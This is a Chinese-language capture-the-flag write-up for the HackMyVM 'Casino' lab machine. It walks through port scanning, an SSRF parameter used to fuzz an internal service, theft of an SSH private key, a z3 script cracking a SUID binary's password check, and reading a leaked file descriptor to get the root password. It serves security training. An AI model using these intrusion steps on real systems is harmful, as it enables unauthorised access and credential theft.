---
date: 2025-02-23T07:49:05+08:00
title : 'HackMyVM-Casino'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.31.229 -p 22,80 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-24 23:44 EST
Nmap scan report for casino (192.168.31.229)
Host is up (0.00096s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2 (protocol 2.0)
| ssh-hostkey:
|   256 3b:20:d0:ba:e2:7a:8a:01:8a:35:3b:52:08:b0:c6:a8 (ECDSA)
|_  256 74:76:0a:61:d4:2c:9b:45:36:00:4d:c8:d8:be:0b:89 (ED25519)
80/tcp open  http    Apache httpd 2.4.57 ((Debian))
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-title: Binary Bet Casino
|_http-server-header: Apache/2.4.57 (Debian)
MAC Address: 08:00:27:1D:D5:CD (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ curl 192.168.31.229/robots.txt
good luck :)
```

![截图 1](assets/001.png)

我们注册一个账号

![截图 2](assets/002.png)

我们玩一下游戏，当输到 0 之后发现开始加载，我们看一下 bp 的信息

![截图 3](assets/003.png)

![截图 4](assets/004.png)

![截图 5](assets/005.png)

可以看到这个链接可以重定向到这里。

我们在 bp 里面跑一下

![截图 6](assets/006.png)

可以看到有服务绑定了 6969 端口，但是并没有对外开放

```text
http://192.168.31.229/casino/explainmepls.php?learnabout=127.0.0.1:6969
```

这里我用 FUZZ 不太好用，最后看的别的师傅的 wp 使用 gobuster

```text
$ gobuster fuzz -u "http://192.168.31.229/casino/explainmepls.php?learnabout=127.0.0.1:6969/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -b 400 -c "PHPSESSID=cjgtvidr5mt8ia5c9gum83t7n9" -a "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0" --exclude-length "1128"
Found: [Status=200] [Length=1405] [Word=codebreakers] http://192.168.31.229/casino/explainmepls.php?learnabout=127.0.0.1:6969/codebreakers

Found: [Status=200] [Length=23553] [Word=server-status] http://192.168.31.229/casino/explainmepls.php?learnabout=127.0.0.1:6969/server-status

Found: [Status=200] [Length=1967] [Word=%3FRID%3D2671] http://192.168.31.229/casino/explainmepls.php?learnabout=127.0.0.1:6969/%3FRID%3D2671
```

![截图 7](assets/007.png)

![截图 8](assets/008.png)

![截图 9](assets/009.png)

进一步访问，获得私钥

```text
$ ssh-keygen -y -f id_rsa
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDJrO/2t7UGksVw+YfqMpuDuSNMi01h82VEG1+lL3dqE92sE4cnBgmD5YcB6HaXFayuNOW9gHuAeCvYIPDxdne2jkTaXHTq59ofdRFnVbFidQ42uAlCoLN42eI/+gua/m40nJ6ORTiw0oCvDqfoOhiYXMDmq6i23iCIb5wGXqk7DA64GIEiRNnJd+JbKnlw35025gqAX1kqwstsa69QVtRaZJnDGbFU5VbthABAYuJYwg9GZ931vU8ofF/y1LxpvSMwNeT+qD/uyDLEppB95TVguWRJwnuNq6bQJx35smnjsnXVpMKE7Izru00AMtlS/1cXrkG7NO1jtv0BK0pfG3kfHB+C3l09rbiWhLH6WeWft/1ajvJcIEfDtdA86bVqpeUHi8Ow5IIR2Z15g14LGSp525fiMRgrbUGEsARjxm2k+avgplGp59vVzg8ytRZ7ueEx9CLCnbLrYBG3BLmE2cC+z51w42UpRFxOC99nccjpRgvRCoPLdz67Hm7Jy2nXqGk= shimmer@casino

$ ssh -i id_rsa shimmer@192.168.31.229
shimmer@casino:~$ id
uid=1001(shimmer) gid=1001(shimmer) grupos=1001(shimmer),100(users)

shimmer@casino:~$ cat user.txt
casinousergobrrr

shimmer@casino:~$ ls -la
total 48
drwx------ 3 shimmer shimmer  4096 jun 14  2023 .
drwxr-xr-x 4 root    root     4096 jun 14  2023 ..
lrwxrwxrwx 1 shimmer shimmer     9 jun 14  2023 .bash_history -> /dev/null
-rw-r--r-- 1 shimmer shimmer   220 jun 14  2023 .bash_logout
-rw-r--r-- 1 shimmer shimmer  3526 jun 14  2023 .bashrc
-rwsr-xr-x 1 root    root    16432 jun 14  2023 pass
-rw-r--r-- 1 shimmer shimmer   807 jun 14  2023 .profile
drwx------ 2 shimmer shimmer  4096 jun 14  2023 .ssh
-rw-r--r-- 1 root    root       17 jun 14  2023 user.txt
```

![截图 10](assets/010.png)

![截图 11](assets/011.png)

稍微给它优化一下

我们看到需要经过 checkPasswd 这个函数

![截图 12](assets/012.png)

我们写一个脚本进行计算

```text
$ cat getpasswd.py
from z3 import *

# 创建26个变量，每个变量表示字符串中对应位置的字符
a = [Int('a[%d]' % i) for i in range(26)]

# 创建一个 Z3 solver 实例
solver = Solver()

# 添加字符范围约束（假设字符在可打印的 ASCII 范围内）
for i in range(26):
    solver.add(32 <= a[i], a[i] <= 126)

# 约束条件列表
constraints = [
    a[0] - a[20] == -10,
    a[1] + a[6] == 208,
    a[2] - a[4] == 10,
    a[3] - a[14] == -2,
    a[4] * a[25] == 10100,
    a[5] + a[17] == 219,
    a[6] - a[10] == -11,
    a[7] - a[20] == -10,
    a[8] * a[17] == 11845,
    a[9] - a[18] == -7,
    a[10] - a[24] == 1,
    a[11] * a[4] == 9797,
    a[12] - a[3] == 3,
    a[13] * a[11] == 11252,
    a[14] - a[13] == -2,
    a[15] == a[23],
    a[16] - a[8] == -5,
    a[17] * a[7] == 10815,
    a[18] - a[14] == -2,
    a[19] - a[0] == -8,
    a[20] - a[23] == 4,
    a[21] + a[7] == 220,
    a[22] - a[1] == 15,
    a[23] == a[15],
    a[24] * a[2] == 12654,
    a[25] - a[12] == -15
]

# 添加约束条件
for constraint in constraints:
    solver.add(constraint)

# 检查约束是否满足
if solver.check() == sat:
    model = solver.model()
    result = ''.join([chr(model[a[i]].as_long()) for i in range(26)])
    print("A：", result)
else:
    print("Wrong!")

$ python getpasswd.py
A： ihopethisisastrongpassword
```

密码2 ultrasecretpassword\

```text
shimmer@casino:~$ ./pass
Passwd: ihopethisisastrongpassword
Correct pass
Second Passwd: ultrasecretpassword
$ id
uid=1001(shimmer) gid=1001(shimmer) grupos=1001(shimmer),100(users)
```

我们在看到 IDA 里面的代码

![截图 13](assets/013.png)

这里打开了 /opt/root.pass 是没有关闭的

所以我们可以去管道里面把它弄出来

```text
$ lsof /opt/root.pass
lsof: status error on /o: No such file or directory
COMMAND  PID    USER   FD   TYPE DEVICE SIZE/OFF   NODE NAME
sh      1039 shimmer    3r   REG    8,1       15 522246 /opt/root.pass

$ cd /proc/1039/fd

$ ls -la
total 0
dr-x------ 2 shimmer shimmer  0 feb 25 16:19 .
dr-xr-xr-x 9 shimmer shimmer  0 feb 25 16:18 ..
lrwx------ 1 shimmer shimmer 64 feb 25 16:19 0 -> /dev/pts/0
lrwx------ 1 shimmer shimmer 64 feb 25 16:19 1 -> /dev/pts/0
lrwx------ 1 shimmer shimmer 64 feb 25 16:19 10 -> /dev/tty
lrwx------ 1 shimmer shimmer 64 feb 25 16:19 2 -> /dev/pts/0
lr-x------ 1 shimmer shimmer 64 feb 25 16:19 3 -> /opt/root.pass
$ cat /opt/root/pass
cat: /opt/root/pass: No existe el fichero o el directorio
$ cat /opt/root.pass
cat: /opt/root.pass: Permiso denegado
$ cat <&3
masteradmin420

shimmer@casino:~$ su
Contraseña: masteradmin420
root@casino:/home/shimmer# cd
root@casino:~# id
uid=0(root) gid=0(root) grupos=0(root)


root@casino:~# cat r0ot.txt
symboliclove4u
```
